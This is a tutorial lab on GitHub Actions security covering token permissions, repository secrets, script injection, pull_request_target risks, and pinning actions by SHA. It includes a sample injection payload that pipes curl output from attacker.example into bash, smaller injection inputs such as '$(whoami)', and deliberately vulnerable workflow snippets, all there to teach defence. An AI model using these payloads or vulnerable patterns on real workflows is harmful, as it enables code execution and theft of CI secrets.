# GH Action 12 - Security

## Objective

Understand how to secure GitHub Actions workflows by controlling token permissions, handling secrets and using secure authentication mechanisms.

## Topics

- `GITHUB_TOKEN` and workflow permissions.
- Principle of least privilege.
- Repository secrets.
- Untrusted input and script injection.
- Pull request security and `pull_request_target`.
- Pinning third-party actions and keeping them updated.
- OpenID Connect (OIDC).
- Short-lived credentials.

## GITHUB_TOKEN

GitHub automatically creates a `GITHUB_TOKEN` for each workflow run.

This temporary token allows workflows to interact with the repository and GitHub APIs without requiring a personal access token.

Its permissions can be controlled at the workflow or job level using the `permissions` keyword.

### Principle of Least Privilege

A workflow should receive only the permissions it needs to perform its tasks.

The workflow starts by disabling all token permissions:

```yaml
permissions: {}
```

Individual jobs can then request the permissions they need:

```yaml
jobs:
  token-permissions:
    permissions:
      contents: read
```

Workflow-level permissions establish the default permission set for jobs.

A job can define its own permissions to request a more specific set of access rights.

When a job declares its own permissions, unspecified permissions are set to `none`.

This follows the principle of least privilege: grant the minimum access necessary for each job.

### Understanding contents Permissions

The `contents` permission controls access to repository contents.

- `read`: allows retrieving repository contents.
- `write`: also allows modifying repository contents.

In this lab, `contents: read` is sufficient because the job retrieves the repository README through the GitHub API.

### Using GITHUB_TOKEN with GitHub CLI

The workflow exposes the token to GitHub CLI through the `GH_TOKEN` environment variable:

```yaml
- name: Read repository README
  env:
    GH_TOKEN: ${{ github.token }}
  run: |
    gh api "repos/$GITHUB_REPOSITORY/contents/README.md" \
      --jq '.name'
```

`GITHUB_TOKEN` and `GH_TOKEN` are not two different credentials:

- `GITHUB_TOKEN` is the temporary token provided by GitHub Actions.
- `GH_TOKEN` is the environment variable through which GitHub CLI receives that token.

GitHub CLI automatically uses `GH_TOKEN` to authenticate API requests.

Passing the token through an environment variable avoids placing its value directly into the command.

## Repository Secrets

Repository secrets allow sensitive values to be stored securely in GitHub and used by workflows.

Examples include:

- API keys.
- Deployment credentials.
- Access tokens.
- External service credentials.

Secrets are configured in the repository under:

**Settings → Secrets and variables → Actions**

A workflow accesses a secret through the `secrets` context:

```yaml
env:
  LAB_DEMO_SECRET: ${{ secrets.LAB_DEMO_SECRET }}
```

The secret is passed to the step as an environment variable.

This allows commands in that step to use the value without hardcoding it into the workflow.

### Handling Secrets Safely

Secrets should never be printed in workflow logs.

GitHub attempts to mask secret values in logs, but masking should not be treated as a security mechanism.

Instead, check whether a secret is available without displaying its value:

```yaml
- name: Check repository secret
  env:
    LAB_DEMO_SECRET: ${{ secrets.LAB_DEMO_SECRET }}
  run: |
    if [[ -n "$LAB_DEMO_SECRET" ]]; then
      echo "Repository secret is available."
    else
      echo "::error::Repository secret is missing."
      exit 1
    fi
```

Workflows triggered by pull requests from forks do not receive repository secrets by default.

This prevents untrusted pull request code from accessing sensitive repository credentials.

## Untrusted Input

Many context values can be chosen by people outside your team:

- Pull request titles and bodies: `github.event.pull_request.title`, `github.event.pull_request.body`.
- Branch names: `github.head_ref`.
- Issue titles, bodies and comments.
- Commit messages and author names.
- Inputs typed into `workflow_dispatch`.

### Script Injection

`${{ }}` expressions are substituted into the script **before** the shell runs it.

This step is vulnerable:

```yaml
- run: echo "Title: ${{ github.event.pull_request.title }}"
```

If someone opens a pull request titled `$(curl -s https://attacker.example | bash)`, the runner executes:

```bash
echo "Title: $(curl -s https://attacker.example | bash)"
```

The attacker's command runs with the job's token and any secrets available to the step.

The fix is to pass the value through an environment variable:

```yaml
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: printf 'Title: %s\n' "$PR_TITLE"
```

The shell now reads `$PR_TITLE` as data. Its contents are never parsed as code.

The `untrusted-input` job in this lab follows this pattern for a dispatch input, the pull request title and the head branch.
The dispatch input defaults to `$(whoami)`: the job prints that text literally instead of running it.

**Rule:** never place `${{ }}` inside `run` for values someone else can control. Map them to `env` first.
The same rule applies to `script` in `actions/github-script`, where `${{ }}` becomes JavaScript code.

### pull_request vs pull_request_target

| | `pull_request` | `pull_request_target` |
|---|---|---|
| Workflow file used | From the pull request's merge commit | From the base branch |
| Fork PRs get secrets | No | **Yes** |
| Fork PRs get a write token | No (read-only) | **Yes**, within the workflow's `permissions` |
| Default checkout | The pull request's code | The base branch |

`pull_request_target` exists for jobs that must write to the repository, such as labeling or commenting on pull requests from forks.

It is safe only while the workflow **never runs code from the pull request**.
This combination is dangerous:

```yaml
on: pull_request_target

steps:
  - uses: actions/checkout@v6
    with:
      ref: ${{ github.event.pull_request.head.sha }}  # attacker's code
  - run: npm install && npm test                    # runs attacker's scripts with secrets
```

`npm install`, `npm test`, build scripts and test files all come from the pull request, so the attacker controls what runs, and it runs with secrets and a write token.

Use `pull_request` to build and test contributions. Reserve `pull_request_target` for jobs that only read metadata such as labels or titles, and never check out or run the pull request's code.

## Third-party Actions

`uses: actions/checkout@v6` runs code written by someone else with your job's token and secrets.

### Pinning Actions

A tag such as `v6` can be moved by whoever controls the action's repository.
If that repository is compromised, every workflow using the tag runs the new code on its next run.

A full commit SHA cannot be moved:

```yaml
- uses: actions/checkout@<full-40-character-commit-sha> # v6.0.0
```

The comment records which version the SHA refers to.

| Reference | Example | Can change? |
|---|---|---|
| Major tag | `@v6` | Yes, moves to every new v6 release |
| Exact tag | `@v6.0.0` | Yes, tags can be force-pushed |
| Commit SHA | `@<40-character SHA>` | No |

These labs use major tags so the examples stay readable.
For production workflows, pinning to a full SHA, at least for actions outside the `actions/` organization, is the recommended practice.

Find the SHA for a tag with GitHub CLI:

```bash
gh api repos/actions/checkout/commits/v6 --jq .sha
```

### Keeping Actions Updated

Pinned actions do not update themselves. Dependabot can open pull requests when new versions are released.

This repository includes `.github/dependabot.yml`:

```yaml
version: 2
updates:
  - package-ecosystem: github-actions
    directories:
      - /
      - /.github/actions/*
    schedule:
      interval: weekly
    groups:
      github-actions:
        patterns:
          - '*'
```

- `/` makes Dependabot check the workflows under `.github/workflows`.
- `/.github/actions/*` adds the local composite actions, which use actions such as `actions/setup-node`.
- `groups` bundles all updates into one pull request instead of one per action.

Dependabot updates both tags and pinned SHAs, and keeps the version comment next to a SHA in sync.

## Experiments

### 1. Verify Read Access

Inspect `.github/workflows/gh-action-12-security.yml`.

- Find the workflow-level `permissions: {}` declaration.
- Find the job-level `contents: read` permission.
- Run the workflow.
- Verify that the GitHub API request succeeds and prints `README.md`.

### 2. Verify Restricted Permissions

The `token-permissions` job also attempts to create an issue using the GitHub API.

The request requires the `issues: write` permission, which the job does not have.

Run the workflow and inspect the logs.

Expected result:

- `Resource not accessible by integration (HTTP 403)`.
- The workflow handles this expected rejection.
- The job completes successfully.
- No issue is created.

The step captures the API error instead of allowing the command failure to terminate the script.    
It checks for HTTP 403 and treats that response as the expected result. Any other response causes the step to fail.

This demonstrates that a job cannot perform an operation for which its token lacks permission.

### 3. Compare Workflow and Job Permissions

Move `contents: read` from the job-level `permissions` block to the workflow-level `permissions` block.

Remove the job-level `permissions` block entirely, then run the workflow again.

Observe that the job inherits the workflow-level permissions.

This demonstrates the difference between workflow defaults and job-specific permissions.

Remember: when a job declares its own permissions, unspecified permissions are set to `none`.

### 4. Use a Repository Secret

Create a repository secret named `LAB_DEMO_SECRET`.

- Open repository Settings.
- Navigate to Secrets and variables → Actions.
- Add the secret with a harmless dummy value.
- Inspect the `repository-secrets` job in the workflow.
- Run the workflow.

Expected result:

- The job receives the repository secret.
- The step checks whether the secret is available.
- The logs display `Repository secret is available.`
- The actual secret value is never printed.

### 5. Observe Secret Availability

The workflow skips the secrets job for pull requests originating from forks.

Understand why GitHub restricts access to repository secrets in these workflows.

Do not attempt to expose secrets to untrusted pull request code.

### 6. Observe Safe Handling of Untrusted Input

Run the workflow manually and keep the default input:

```bash
gh workflow run gh-action-12-security.yml --ref main
```

Inspect the `untrusted-input` job logs.

Expected result:

- `Untrusted text: $(whoami)` is printed literally.
- The command inside the text is never executed.

Run it again with a different input:

```bash
gh workflow run gh-action-12-security.yml --ref main -f untrusted-text='"; echo INJECTED; echo "'
```

The text is still printed exactly as written.

### 7. Observe Script Injection

Do this only in your own repository, and revert it afterwards.

Temporarily change the step in the `untrusted-input` job to place the expression directly in the script:

```yaml
run: |
  echo "Untrusted text: ${{ inputs.untrusted-text || '$(whoami)' }}"
```

Run the workflow with the default input.

Expected result:

- The log prints `Untrusted text: runner`, the output of `whoami`.
- The text was executed as a shell command.

Open the step's log and expand the script header to see the substituted script.
Restore the `env` version after the experiment.

### 8. Pin an Action to a Commit SHA

Look up the commit SHA of a tag:

```bash
gh api repos/actions/checkout/commits/v6 --jq .sha
```

In one workflow, replace `actions/checkout@v6` with `actions/checkout@<sha> # v6` and run it.

- The workflow behaves the same.
- The reference can no longer be changed by moving the tag.

### 9. Review Dependabot Updates

Inspect `.github/dependabot.yml`.

Enable Dependabot version updates under **Settings → Code security** if they are not already enabled.

- Wait for, or trigger through **Insights → Dependency graph → Dependabot**, a version check.
- Inspect any pull request that bumps an action version.
- Notice that the pull request changes only the `uses:` reference.

## Run the Workflow

The workflow runs on pushes to `main` and pull requests that change this lab or its workflow. It can also be started manually:

```bash
gh workflow run gh-action-12-security.yml --ref main
gh run list
gh run watch
gh run view --log
```

## Expected Result

Understand how GitHub creates `GITHUB_TOKEN`, how workflow and job permissions control its access,    
how repository secrets are passed safely to workflow steps,    
and why granting only the permissions and credentials a job needs is an important security practice.

Understand why untrusted input must be passed through environment variables instead of `${{ }}` inside scripts,    
why `pull_request_target` must never run pull request code,    
and how pinning actions to commit SHAs and updating them with Dependabot protects workflows from compromised dependencies.

Further experiments in this lab will cover OIDC.
